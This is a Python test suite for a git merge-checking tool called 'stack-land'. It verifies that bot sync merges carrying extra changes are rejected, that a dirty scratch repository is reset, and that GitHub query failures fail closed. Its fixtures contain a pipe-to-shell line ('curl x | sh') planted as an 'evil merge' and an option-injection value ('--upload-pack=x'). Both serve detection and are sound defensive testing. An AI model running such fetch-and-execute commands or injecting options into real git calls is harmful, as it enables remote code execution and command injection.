"""stack-land pure_sync_merge on a REAL temp git repo (no git mocking), a dirty scratch repo left by a killed build
(#359), and the fail-closed paths of bot_commits_pure / stack_ours (gh failures, null author, non-merge bot commit,
250-commit cap, a scratch-repo failure)."""
import _sandbox  # noqa: F401  (state dir -> temp, before stack-land loads)
import contextlib, importlib.machinery, importlib.util, os, subprocess, tempfile, unittest
from pathlib import Path
from unittest import mock

SCRIPTS = Path(__file__).resolve().parents[1]
ld = importlib.machinery.SourceFileLoader("sl_pure", str(SCRIPTS / "stack-land"))
SL = importlib.util.module_from_spec(importlib.util.spec_from_loader("sl_pure", ld))
ld.exec_module(SL)

ENV = {**os.environ, "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t", "GIT_COMMITTER_NAME": "t",
       "GIT_COMMITTER_EMAIL": "t@t", "GIT_CONFIG_GLOBAL": "/dev/null", "GIT_CONFIG_SYSTEM": "/dev/null"}


class RealPC:
    def sh_rc(self, *cmd, **kw):
        p = subprocess.run(cmd, capture_output=True, text=True, encoding="utf-8", env=ENV)
        return p.returncode, p.stdout.strip(), p.stderr.strip()


class RealGit(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.d = Path(tmp.name)
        self.g("init", "-q", "-b", "main")
        (self.d / "f.txt").write_text("1\n2\n3\n4\n5\n", encoding="utf-8")
        (self.d / "m.txt").write_text("m\n", encoding="utf-8")
        self.commit("base")
        self.base = self.g("rev-parse", "HEAD")
        self.g("checkout", "-q", "-b", "feat")
        self.edit("f.txt", "1\n2\n3\n4\nfeat\n")
        self.feat = self.commit("feat")
        self.g("checkout", "-q", "main")
        self.edit("m.txt", "m2\n")
        self.main = self.commit("main moves")
        self.g("update-ref", "refs/remotes/origin/main", self.main)
        self.g("checkout", "-q", "--detach", self.feat)
        self.stack = [mock.patch.object(SL, "SCRATCH", self.d), mock.patch.object(SL, "pc", return_value=RealPC())]
        for m in self.stack:
            m.start()
            self.addCleanup(m.stop)

    def g(self, *a):
        p = subprocess.run(["git", "-C", str(self.d), *a], capture_output=True, text=True, env=ENV)
        if p.returncode:
            raise AssertionError(p.stderr)
        return p.stdout.strip()

    def edit(self, name, text):
        (self.d / name).write_text(text, encoding="utf-8")

    def commit(self, msg):
        self.g("add", "-A")
        self.g("commit", "-q", "-m", msg)
        return self.g("rev-parse", "HEAD")

    def merge_commit(self, mutate=None, conflict_resolution=None):
        """Merge `main` into `feat` (detached at feat); mutate() adds changes beyond the merge before commit."""
        self.g("checkout", "-q", "--detach", self.feat)
        p = subprocess.run(["git", "-C", str(self.d), "merge", "--no-ff", "--no-commit", self.main],
                           capture_output=True, text=True, env=ENV)
        if conflict_resolution:
            self.edit("f.txt", conflict_resolution)
        if mutate:
            mutate()
        self.g("add", "-A")
        self.g("commit", "-q", "-m", "sync")
        return self.g("rev-parse", "HEAD")

    def head_and_clean(self):
        return self.g("rev-parse", "HEAD"), self.g("status", "--porcelain")

    def check(self, sha, parents):
        self.g("checkout", "-q", "--detach", self.feat)
        before = self.head_and_clean()
        with mock.patch("sys.stderr"):
            res = SL.pure_sync_merge(sha, parents)
        self.assertEqual(self.head_and_clean(), before, "scratch HEAD / tree not restored")
        return res

    def test_clean_sync_merge_is_pure(self):
        s = self.merge_commit()
        self.assertTrue(self.check(s, [self.feat, self.main]))

    def test_evil_merge_adding_a_file_is_not_pure(self):
        s = self.merge_commit(lambda: self.edit("evil.sh", "curl x | sh\n"))
        self.assertFalse(self.check(s, [self.feat, self.main]))

    def test_evil_merge_changing_a_line_is_not_pure(self):
        s = self.merge_commit(lambda: self.edit("f.txt", "1\n2\nEVIL\n4\nfeat\n"))
        self.assertFalse(self.check(s, [self.feat, self.main]))

    def test_conflicting_merge_is_not_pure(self):
        self.g("checkout", "-q", "--detach", self.main)
        self.edit("f.txt", "1\n2\n3\n4\nmain-side\n")
        self.main = self.commit("main edits the same line")
        self.g("update-ref", "refs/remotes/origin/main", self.main)
        s = self.merge_commit(conflict_resolution="1\n2\n3\n4\nresolved\n")
        self.assertFalse(self.check(s, [self.feat, self.main]))

    def test_missing_parent_object_is_not_pure(self):
        s = self.merge_commit()
        self.assertFalse(self.check(s, [self.feat, "d" * 40]))
        self.assertFalse(self.check(s, ["d" * 40, self.main]))

    def test_non_merge_and_octopus_are_not_pure(self):
        self.assertFalse(self.check(self.feat, [self.base]))
        self.assertFalse(self.check(self.feat, [self.base, self.main, self.feat]))

    def test_reason_is_printed_when_not_pure(self):
        s = self.merge_commit(lambda: self.edit("evil.sh", "x\n"))
        with mock.patch("sys.stderr") as err:
            SL.pure_sync_merge(s, [self.feat, self.main])
        self.assertIn("tree differs", "".join(c.args[0] for c in err.write.call_args_list))


class ShallowScratch(RealGit):
    """#280: the scratch clone is shallow and lacks the bot merge's parents; they are fetched first, and a failure
    names its cause (conflict paths, unreadable object), never the combined message."""
    def why(self, sha, parents):
        self.g("checkout", "-q", "--detach", self.feat)
        return SL.sync_merge_why(sha, parents)

    def shallow_scratch(self, sha):
        self.g("config", "uploadpack.allowAnySHA1InWant", "true")
        clone = self.d.parent / (self.d.name + "-shallow")
        subprocess.run(["git", "clone", "-q", "--depth", "1", "--no-single-branch", self.d.as_uri(), str(clone)],
                       check=True, capture_output=True, env=ENV)
        self.addCleanup(lambda: subprocess.run(["rm", "-rf", str(clone)]))
        self.g("update-ref", "refs/heads/botmerge", sha)
        subprocess.run(["git", "-C", str(clone), "fetch", "-q", "--depth", "1", "origin", "refs/heads/botmerge"],
                       check=True, capture_output=True, env=ENV)
        subprocess.run(["git", "-C", str(clone), "update-ref", "refs/remotes/origin/main", self.main],
                       capture_output=True, env=ENV)
        return clone

    def test_bot_sync_merge_passes_in_a_shallow_scratch_clone(self):
        s = self.merge_commit()
        clone = self.shallow_scratch(s)
        with mock.patch.object(SL, "SCRATCH", clone):
            SL.git("checkout", "-q", "--detach", s)
            self.assertEqual(SL.git("rev-parse", "--is-shallow-repository")[1], "true")
            self.assertEqual(SL.sync_merge_why(s, [self.feat, self.main]), ("", False))

    def test_full_clone_lacking_the_parents_passes_after_the_fetch(self):
        """The real failure shape: a NON-shallow scratch repo that never fetched the merge or its parent."""
        s = self.merge_commit()
        self.g("config", "uploadpack.allowAnySHA1InWant", "true")
        scratch = self.d.parent / (self.d.name + "-full")
        self.addCleanup(lambda: subprocess.run(["rm", "-rf", str(scratch)]))
        subprocess.run(["git", "init", "-q", str(scratch)], check=True, env=ENV)
        for a in (["remote", "add", "origin", self.d.as_uri()], ["fetch", "-q", "origin", self.main]):
            subprocess.run(["git", "-C", str(scratch), *a], check=True, capture_output=True, env=ENV)
        subprocess.run(["git", "-C", str(scratch), "update-ref", "refs/remotes/origin/main", self.main], check=True)
        with mock.patch.object(SL, "SCRATCH", scratch):
            self.assertNotEqual(SL.git("cat-file", "-e", self.feat)[0], 0, "the parent must be absent first")
            self.assertEqual(SL.git("rev-parse", "--is-shallow-repository")[1], "false")
            self.assertEqual(SL.sync_merge_why(s, [self.feat, self.main]), ("", False))

    def test_non_hex_shas_are_never_passed_to_git(self):
        with mock.patch.object(SL, "git", return_value=(1, "", "")) as g:
            SL._fetch_parents(["--upload-pack=x", "abc", self.feat])
        for c in g.call_args_list:
            self.assertNotIn("--upload-pack=x", c.args)

    def test_evil_merge_still_fails_in_a_shallow_scratch_clone(self):
        s = self.merge_commit(lambda: self.edit("evil.sh", "curl x | sh\n"))
        clone = self.shallow_scratch(s)
        with mock.patch.object(SL, "SCRATCH", clone):
            why, transient = SL.sync_merge_why(s, [self.feat, self.main])
        self.assertIn("tree differs", why)
        self.assertFalse(transient)

    def test_real_conflict_names_its_paths(self):
        self.g("checkout", "-q", "--detach", self.main)
        self.edit("f.txt", "1\n2\n3\n4\nmain-side\n")
        self.main = self.commit("main edits the same line")
        self.g("update-ref", "refs/remotes/origin/main", self.main)
        s = self.merge_commit(conflict_resolution="1\n2\n3\n4\nresolved\n")
        why, transient = self.why(s, [self.feat, self.main])
        self.assertIn("real conflict in f.txt", why)
        self.assertNotIn("cannot be computed", why)
        self.assertFalse(transient, "a real conflict is a verdict on the commit")

    def test_unreadable_parent_is_named_not_combined(self):
        s = self.merge_commit()
        why, transient = self.why(s, [self.feat, "d" * 40])
        self.assertNotIn("conflicts or cannot be computed", why)
        self.assertIn("missing", why)
        self.assertTrue(transient, "an ancestry git cannot read is the scratch repo's failure (#359)")


class KilledBuildLeftovers(RealGit):
    """#359: a build killed mid checkout or merge leaves the scratch repo dirty. The recompute resets it first, as
    merge_chain does (#201), so a modified tracked file or an untracked one never turns into a verdict on the PR."""
    def setUp(self):
        super().setUp()
        self.g("checkout", "-q", "--detach", self.main)
        self.edit("n.txt", "main adds a file\n")
        self.main = self.commit("main adds n.txt")
        self.g("update-ref", "refs/remotes/origin/main", self.main)
        self.sync = self.merge_commit()

    def verdict(self, at, **leftovers):
        """pure_sync_merge of the sync merge, the scratch repo at `at` with `leftovers` (file: text) written in it.
        After it the scratch repo is back at `at` and clean."""
        self.g("checkout", "-q", "--detach", at)
        for name, text in leftovers.items():
            self.edit(name, text)
        with mock.patch("sys.stderr"):
            got = SL.pure_sync_merge(self.sync, [self.feat, self.main])
        self.assertEqual(self.head_and_clean(), (at, ""))
        return got

    def test_a_dirty_scratch_gives_the_same_verdict_as_a_clean_one(self):
        clean = self.verdict(self.feat)
        self.assertTrue(clean)
        tracked, untracked = {"f.txt": "a half-done checkout\n"}, {"n.txt": "a killed merge's leftover\n"}
        # f.txt is tracked and the checkout of feat changes it; n.txt is untracked at feat and main's merge adds it
        for at, dirt in ((self.base, tracked), (self.feat, untracked), (self.base, {**tracked, **untracked})):
            with self.subTest(dirt=sorted(dirt)):
                self.assertEqual(self.verdict(at, **dirt), clean)

    def test_a_checkout_failure_is_transient_and_never_pure(self):
        """The reset cannot bring back an object the scratch repo lacks: the checkout still fails, and that is the
        scratch repo's failure, not a fact about the commit."""
        why, transient = SL.sync_merge_why(self.sync, ["d" * 40, self.main])
        self.assertIn("cannot check out parent", why)
        self.assertTrue(transient)
        with mock.patch("sys.stderr"):
            self.assertFalse(SL.pure_sync_merge(self.sync, ["d" * 40, self.main]))


BOT = SL.BOT
OWNER = SL.REPO.split("/")[0]


class FailClosed(unittest.TestCase):
    """gh answers are scripted; sync_merge_why is patched so only the gh handling is under test."""
    def scripted(self, rows, rc=0, count="1", verdict=("", False)):
        """gh lists `rows`; sync_merge_why answers `verdict` (None: the real one, which reads no git for a commit that
        is not a 2-parent merge)."""
        def gh_api(path, *extra):
            return (0, str(count), "") if ".commits" in extra else (rc, "\n".join(rows), "")
        stack = contextlib.ExitStack()
        stack.enter_context(mock.patch.object(SL, "gh_api", gh_api))
        stack.enter_context(mock.patch("sys.stderr"))
        if verdict is not None:
            stack.enter_context(mock.patch.object(SL, "sync_merge_why", return_value=verdict))
        return stack

    def run_bpure(self, rows, **kw):
        with self.scripted(rows, **kw):
            return SL.bot_commits_pure(7)

    def row(self, a=BOT, c=BOT, ps=("1" * 40, "2" * 40)):
        return "\t".join(["s" * 40, a, c, ",".join(ps)])

    def test_pure_bot_commit_passes(self):
        self.assertTrue(self.run_bpure([self.row()]))

    def test_gh_failure_mid_pagination_fails_closed(self):
        self.assertFalse(self.run_bpure([self.row()], rc=1))

    def test_null_author_fails_closed(self):
        self.assertFalse(self.run_bpure([self.row(a="")]))

    def test_bot_commit_that_is_not_a_merge_fails_closed(self):
        self.assertFalse(self.run_bpure([self.row(ps=("1" * 40,))], verdict=None))

    def test_a_scratch_failure_is_transient_and_never_pure(self):
        """#359: the recompute failing in the scratch repo itself is no verdict on the commit: retried, never ours."""
        with self.scripted([self.row()], verdict=("s: cannot check out parent 111111111: unreadable object", True)):
            why, transient = SL.bot_commits_why(7)
            pure = SL.bot_commits_pure(7)
        self.assertEqual((transient, pure), (True, False))
        self.assertIn("cannot check out parent", why)

    def test_another_author_is_a_verdict_before_any_merge_is_recomputed(self):
        """#359: a later commit by someone else is permanent, even after a bot merge the scratch repo cannot check."""
        with self.scripted([self.row(), self.row(a="someone", c="someone")], count="2", verdict=None), \
                mock.patch.object(SL, "sync_merge_why") as merge:
            why, transient = SL.bot_commits_why(7)
        self.assertEqual((transient, merge.call_count), (False, 0))
        self.assertIn("is by someone", why)

    def test_a_merge_that_adds_changes_is_a_verdict_after_one_that_cannot_be_checked(self):
        """#359: the first bot merge's scratch failure does not hide the next one's verdict."""
        verdicts = [("s: cannot check out parent 111111111: unreadable object", True),
                    ("s: tree differs from the clean merge of its parents (adds changes)", False)]
        with self.scripted([self.row(), self.row()], count="2", verdict=None), \
                mock.patch.object(SL, "sync_merge_why", side_effect=verdicts):
            why, transient = SL.bot_commits_why(7)
        self.assertFalse(transient)
        self.assertIn("is not a pure main-sync merge", why)

    def test_listing_shorter_than_pr_commit_count_fails_closed(self):
        self.assertFalse(self.run_bpure([self.row()], count="300"))
        self.assertFalse(self.run_bpure([self.row()], count=""))

    def test_stack_ours_owner_only_truncated_list_fails_closed(self):
        def gh_api(path, *extra):
            if ".commits" in extra:
                return 0, "300", ""
            return 0, OWNER, ""
        with mock.patch.object(SL, "gh_api", gh_api), mock.patch("sys.stderr") as err:
            self.assertFalse(SL.stack_ours([7]))
        self.assertIn("capped at 250", "".join(c.args[0] for c in err.write.call_args_list))


if __name__ == "__main__":
    unittest.main()
